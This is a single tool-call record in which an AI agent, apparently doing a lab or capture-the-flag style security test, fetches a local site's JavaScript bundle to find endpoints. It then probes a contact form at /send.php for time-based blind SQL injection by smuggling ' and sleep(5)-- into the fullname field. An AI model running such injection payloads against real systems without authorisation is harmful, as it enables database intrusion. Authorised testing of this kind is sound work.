# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"curl -s http://127.0.0.1:32867/bundle.js -o /tmp/bundle.js\nwc -c /tmp/bundle.js\ngrep -o -E '(/send\\.php|/signin|/signup|fetch\\(|XMLHttpRequest|axios|\\.php|api/|/api)' /tmp/bundle.js | sort | uniq -c | sort -rn | head -20\necho '== 时间盲注精测 =='\nfor i in 1 2; do curl -s -o /dev/null -w 'base %{time_total}\\n' -X POST http://127.0.0.1:32867/send.php -d 'email=a%40b.com\u0026fullname=test\u0026phone=123\u0026subject=t'; done\nfor i in 1 2; do curl -s -o /dev/null -w 'sleep5 %{time_total}\\n' -X POST http://127.0.0.1:32867/send.php --data-urlencode \"email=a@b.com\" --data-urlencode \"fullname=test' and sleep(5)-- \" --data-urlencode \"phone=123\" --data-urlencode \"subject=t\"; done"},"identifier":"bundle_endpoints_sleep5"}
```

